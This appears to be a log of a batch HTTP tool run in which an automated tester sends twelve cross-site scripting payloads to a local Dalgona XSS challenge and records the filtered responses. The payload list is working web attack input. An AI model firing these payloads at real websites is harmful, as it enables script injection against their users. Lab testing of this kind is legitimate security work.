# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: xss_payload_batch_round1
- **Call ID**: 3KlJ3URv4pEOsX1fYzpwIlGawH7

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32833
concurrent: 6
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
    /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E
    /page?name=%26%2360%3Bscript%26%2362%3Balert%28%27XSS%27%29%26%2360%3B%2Fscript%26%2362%3B
    /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
    /page?name=%3CIMG%20SRC%3D%22javascript%3Aalert%28%27XSS%27%29%22%3E
    /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cinput%20onfocus%3Dalert%28%27XSS%27%29%20autofocus%3E
    /page?name=%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cmarquee%20onstart%3Dalert%28%27XSS%27%29%3E
    /page?name=%22%20onfocus%3Dalert%28%27XSS%27%29%20autofocus%3D%22
    /page?name=%27%3Balert%28%27XSS%27%29%3B%2F%2F
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 12
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/12] /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E -> Status: 200, Size: 817 bytes
[info] [2/12] /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 817 bytes
[info] [6/12] /page?name=%3CIMG%20SRC%3D%22javascript%3Aalert%28%27XSS%27%29%22%3E -> Status: 200, Size: 817 bytes
[info] [3/12] /page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 817 bytes
[info] [4/12] /page?name=%26%2360%3Bscript%26%2362%3Balert%28%27XSS%27%29%26%2360%3B%2Fscript%26%2362%3B -> Status: 200, Size: 817 bytes
[info] [5/12] /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E -> Status: 200, Size: 817 bytes
[info] [7/12] /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 817 bytes
[info] [8/12] /page?name=%3Cinput%20onfocus%3Dalert%28%27XSS%27%29%20autofocus%3E -> Status: 200, Size: 817 bytes
[info] [9/12] /page?name=%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 817 bytes
[info] [10/12] /page?name=%3Cmarquee%20onstart%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 817 bytes
[info] [11/12] /page?name=%22%20onfocus%3Dalert%28%27XSS%27%29%20autofocus%3D%22 -> Status: 200, Size: 817 bytes
[info] [12/12] /page?name=%27%3Balert%28%27XSS%27%29%3B%2F%2F -> Status: 200, Size: 817 bytes
[info] === Batch Request Summary ===
[info] Total: 12, Success: 12, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-506608957.txt
[info] === Batch HTTP Request Results ===
Total Requests: 12
Successful: 12
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=%3CIMG%20SRC%3D%22javascript%3Aalert%28%27XSS%27%29%22%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%26%2360%3Bscript%26%2362%3Balert%28%27XSS%27%29%26%2360%3B%2Fscript%26%2362%3B
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '('</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #7 ---
Path: /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #8 ---
Path: /page?name=%3Cinput%20onfocus%3Dalert%28%27XSS%27%29%20autofocus%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #9 ---
Path: /page?name=%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #10 ---
Path: /page?name=%3Cmarquee%20onstart%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #11 ---
Path: /page?name=%22%20onfocus%3Dalert%28%27XSS%27%29%20autofocus%3D%22
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '('</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #12 ---
Path: /page?name=%27%3Balert%28%27XSS%27%29%3B%2F%2F
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:47:01 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '('</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3...   200      817       
[info] 2      /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert...   200      817       
[info] 6      /page?name=%3CIMG%20SRC%3D%22javascript%3Aale...   200      817       
[info] 3      /page?name=%3Csvg%20onload%3Dalert%28%27XSS%2...   200      817       
[info] 4      /page?name=%26%2360%3Bscript%26%2362%3Balert%...   200      817       
[info] 5      /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3...   200      817       
[info] 7      /page?name=%3Cbody%20onload%3Dalert%28%27XSS%...   200      817       
[info] 8      /page?name=%3Cinput%20onfocus%3Dalert%28%27XS...   200      817       
[info] 9      /page?name=%3Cdetails%20open%20ontoggle%3Dale...   200      817       
[info] 10     /page?name=%3Cmarquee%20onstart%3Dalert%28%27...   200      817       
[info] 11     /page?name=%22%20onfocus%3Dalert%28%27XSS%27%...   200      817       
[info] 12     /page?name=%27%3Balert%28%27XSS%27%29%3B%2F%2F     200      817       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
